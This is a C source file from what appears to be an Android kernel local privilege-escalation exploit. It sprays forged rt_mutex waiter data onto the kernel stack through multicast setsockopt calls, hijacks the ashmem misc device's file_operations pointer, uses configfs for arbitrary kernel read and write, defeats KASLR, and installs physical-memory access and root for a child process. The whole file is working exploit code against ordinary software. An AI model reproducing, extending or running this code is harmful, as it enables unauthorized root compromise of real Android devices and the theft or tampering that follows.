#include "common.h"

#include <netinet/in.h>

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

/* The CHYC1 stack path is statically aligned, but the first live scheduler
 * fire ended in kernel_panic before a result was logged. Keep this route
 * behind GHOSTLOCK_RUN_UNVERIFIED_ROUTE until the panic is understood. */
#define MCAST_CFI_STAMP_GSR_WAITER_OFF 0xa0
#define MCAST_CFI_STAMP_BUF_SZ 264
#define MCAST_CFI_STAMP_ROUNDS 200000

atomic_int cfi_stage_done;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
int kaslr_step;
uint64_t kaslr_fops_alias;
uint64_t kaslr_open_ptr;
uint64_t kaslr_ioctl_ptr;
uint64_t kaslr_mmap_ptr;
uint64_t kaslr_release_ptr;
uint64_t kaslr_show_fdinfo_ptr;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t kaslr_expected_ioctl;
uint64_t kaslr_expected_mmap;
uint64_t kaslr_expected_release;
uint64_t kaslr_expected_show_fdinfo;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;
atomic_int cfi_stamp_active;
atomic_int cfi_stamp_hold;
atomic_int cfi_stamp_ready;
atomic_int cfi_consume_done;
static int cfi_stamp_fd = -1;
static unsigned char cfi_stamp_buf[MCAST_CFI_STAMP_BUF_SZ];

static void cfi_stamp_build(void) {
  uint64_t waiter[10] = {
    fake_fops,                       /* tree_entry.rb_parent_color = P */
    0,                               /* tree_entry.rb_right = NULL */
    text_addr(ASHMEM_MISC_FOPS),     /* tree_entry.rb_left = C */
    fake_fops,                       /* pi_tree_entry.rb_parent_color = P */
    0,                               /* pi_tree_entry.rb_right = NULL */
    text_addr(ASHMEM_MISC_FOPS),     /* pi_tree_entry.rb_left = C */
    fake_task,                       /* waiter->task */
    fake_lock,                       /* waiter->lock */
    FAKE_WAITER_PRIO,                /* waiter->prio */
    0,                               /* waiter->deadline */
  };
  memset(cfi_stamp_buf, 0, sizeof(cfi_stamp_buf));
  memcpy(cfi_stamp_buf + MCAST_CFI_STAMP_GSR_WAITER_OFF,
         waiter, sizeof(waiter));
}

void do_mcast_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("mcast route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }
  cfi_stamp_fd = socket(AF_INET, SOCK_DGRAM, 0);
  if (cfi_stamp_fd < 0) {
    cfi_last_step = 31;
    cfi_last_errno = errno;
    pr_error("mcast stamp socket failed errno=%d\n", errno);
    return;
  }

  cfi_stamp_build();
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&cfi_stamp_hold, 0);
  atomic_store(&cfi_stamp_ready, 0);
  atomic_store(&cfi_consume_done, 0);
  atomic_store(&cfi_stamp_active, 1);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&punch_consume_go, 1);

  pr_info("mcast stamp start waiter=%d P=%016zx C=%016zx lock=%016zx rounds=%d\n",
          atomic_load(&waiter_tid), fake_fops,
          text_addr(ASHMEM_MISC_FOPS), fake_lock, MCAST_CFI_STAMP_ROUNDS);
  for (int i = 0; i < MCAST_CFI_STAMP_ROUNDS; i++) {
    if (atomic_load(&cfi_stamp_hold)) {
      break;
    }
    (void)setsockopt(cfi_stamp_fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP,
                     cfi_stamp_buf, sizeof(cfi_stamp_buf));
    atomic_store(&cfi_stamp_ready, 1);
  }

  /* Keep the final optval copy resident on this thread's kernel stack while
   * the one sched_setattr PI walk consumes it. */
  int spin = 0;
  while (!atomic_load(&cfi_consume_done) && spin++ < 100000000) {
    __asm__ volatile("yield" ::: "memory");
  }
  atomic_store(&punch_consume_go, 0);
  atomic_store(&cfi_stamp_active, 0);
  int calls = atomic_load(&consumer_calls);
  int success = atomic_load(&consumer_success);
  SYSCHK(close(cfi_stamp_fd));
  cfi_stamp_fd = -1;
  pr_info("mcast route done calls=%d success=%d done=%d step=%d\n",
          calls, success, atomic_load(&cfi_consume_done), cfi_last_step);
  if (calls == 0 || success == 0 || !atomic_load(&cfi_consume_done)) {
    cfi_last_step = 33;
    cfi_last_errno = errno;
    return;
  }
  if (!try_cfi_stage() && !cfi_last_step) {
    cfi_last_step = 32;
  }
}

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

int refresh_fake_fops_text(int fd) {
  struct fops_slot {
    size_t off;
    uint64_t value;
  } slots[] = {
#ifdef CFGOPS_4_19_STYLE
    {FOPS_READ_OFF, text_addr(CONFIGFS_READ_ITER)},
    {FOPS_WRITE_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER)},
#else
    {FOPS_READ_ITER_OFF, text_addr(CONFIGFS_READ_ITER)},
    {FOPS_WRITE_ITER_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER)},
#endif
    {FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL)},
    {FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL)},
    {FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP)},
    {FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN)},
    {FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE)},
    {FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ)},
    {FOPS_SHOW_FDINFO_OFF, text_addr(ASHMEM_SHOW_FDINFO)},
  };

  for (size_t i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
    uintptr_t target = fake_fops + slots[i].off;
    if (kernel_write_data(fd, target, &slots[i].value,
        sizeof(slots[i].value)) !=
        (ssize_t)sizeof(slots[i].value)) {
      return 0;
    }
  }
  return 1;
}

int leak_kernel_base(int fd) {
  /* The slide stage ran before this CFI stage. Read the image mapping
   * directly so this check does not depend on guessed memstart/P0 values. */
  kaslr_fops_alias = text_addr(ASHMEM_FOPS);
  kaslr_open_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_OPEN_OFF);
  kaslr_ioctl_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_IOCTL_OFF);
  kaslr_mmap_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_MMAP_OFF);
  kaslr_release_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_RELEASE_OFF);
  kaslr_show_fdinfo_ptr =
    kernel_read64(fd, kaslr_fops_alias + FOPS_SHOW_FDINFO_OFF);

  if (!is_kernel_ptr(kaslr_open_ptr) || !is_kernel_ptr(kaslr_ioctl_ptr) ||
      !is_kernel_ptr(kaslr_mmap_ptr) || !is_kernel_ptr(kaslr_release_ptr) ||
      !is_kernel_ptr(kaslr_show_fdinfo_ptr)) {
    kaslr_step = 1;
    return 0;
  }

  kaslr_base = kaslr_open_ptr - (ASHMEM_OPEN - KIMAGE_TEXT_BASE);
  kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
  kaslr_done = 1;
  kaslr_expected_ioctl = text_addr(ASHMEM_IOCTL);
  kaslr_expected_mmap = text_addr(ASHMEM_MMAP);
  kaslr_expected_release = text_addr(ASHMEM_RELEASE);
  kaslr_expected_show_fdinfo = text_addr(ASHMEM_SHOW_FDINFO);

  if (kaslr_ioctl_ptr != kaslr_expected_ioctl ||
      kaslr_mmap_ptr != kaslr_expected_mmap ||
      kaslr_release_ptr != kaslr_expected_release ||
      kaslr_show_fdinfo_ptr != kaslr_expected_show_fdinfo) {
    kaslr_done = 0;
    kaslr_step = 2;
    return 0;
  }

  if (!refresh_fake_fops_text(fd)) {
    kaslr_done = 0;
    kaslr_step = 3;
    return 0;
  }

  kaslr_step = 0;
  return 1;
}

int restore_slide_boot_id(int fd) {
  uintptr_t boot_id_data = text_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  slide_bootid_want = text_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_before, sizeof(slide_bootid_before));
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  return slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
         slide_bootid_after == slide_bootid_want;
}

int install_child_root(int fd) {
  return install_pipe_physrw(fd) && install_android_root(fd);
}

int try_cfi_stage(void) {
  cfi_attempts++;
  int fd = open_ashmem_device();
  int dirty = 0;
  int can_read_back = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }

  /* KASLR was resolved before entering this route; use the canonical
   * kernel image mapping instead of an unverified linear-map alias. */
  uintptr_t misc_fops = text_addr(ASHMEM_MISC_FOPS);
  uint64_t original_fops = text_addr(ASHMEM_FOPS);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }
  /* The kernel fops pointer is already redirected to our temporary table.
   * Restore it on every later error path, including a failed probe write. */
  dirty = 1;
  cfi_dirty_seen = 1;

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }
  cfi_read_slot_ret = sizeof(uint64_t);
  can_read_back = 1;

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != fake_fops) {
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!leak_kernel_base(fd)) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

  /* First target-side diagnostic stops after the CFI read/write and KASLR
   * checks. It restores ashmem_misc.fops and clears the temporary table owner
   * without entering the unverified pipe/root stage. */
  const char *cfi_only = getenv("GHOSTLOCK_CFI_ONLY");
  const char *enable_root = getenv("GHOSTLOCK_ENABLE_ROOT");
  if ((cfi_only && strcmp(cfi_only, "1") == 0) ||
      !enable_root || strcmp(enable_root, "1") != 0) {
    ssize_t restore = configfs_write_once(
        fd, misc_fops, &original_fops, sizeof(original_fops));
    cfi_restore_ret = restore;
    uint64_t after = 0;
    ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
    fops_after = after;
    if (restore != (ssize_t)sizeof(original_fops) ||
        ra != (ssize_t)sizeof(after) || after != original_fops) {
      cfi_last_step = 5;
      cfi_last_errno = errno;
      goto fail;
    }

    uint64_t null_owner = 0;
    cfi_owner_ret = configfs_write_once(
        fd, fake_fops, &null_owner, sizeof(null_owner));
    SYSCHK(close(fd));
    if (cfi_owner_ret != (ssize_t)sizeof(null_owner)) {
      cfi_last_step = 7;
      cfi_last_errno = errno;
      return 0;
    }
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    pr_success("cfi-only-pass pid=%d restored_fops=%016llx\n",
               getpid(), (unsigned long long)after);
    return 1;
  }

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    pipe_stage_attempts++;
    if (attempt != 0) {
      reset_pipe_attempt();
    }
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok) {
      break;
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  ssize_t restore = configfs_write_once(
      fd, misc_fops, &original_fops, sizeof(original_fops));
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  if (ra != (ssize_t)sizeof(after) || after != text_addr(ASHMEM_FOPS)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner) &&
      restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (dirty) {
    cfi_restore_ret = configfs_write_once(
        fd, misc_fops, &original_fops, sizeof(original_fops));
    if (can_read_back &&
        cfi_restore_ret == (ssize_t)sizeof(original_fops)) {
      uint64_t after_fail = 0;
      if (configfs_read_once(fd, misc_fops, &after_fail, sizeof(after_fail)) ==
          (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
      }
    }
    uint64_t null_owner_fail = 0;
    cfi_owner_ret = configfs_write_once(
        fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
  }
  SYSCHK(close(fd));
  return 0;
}

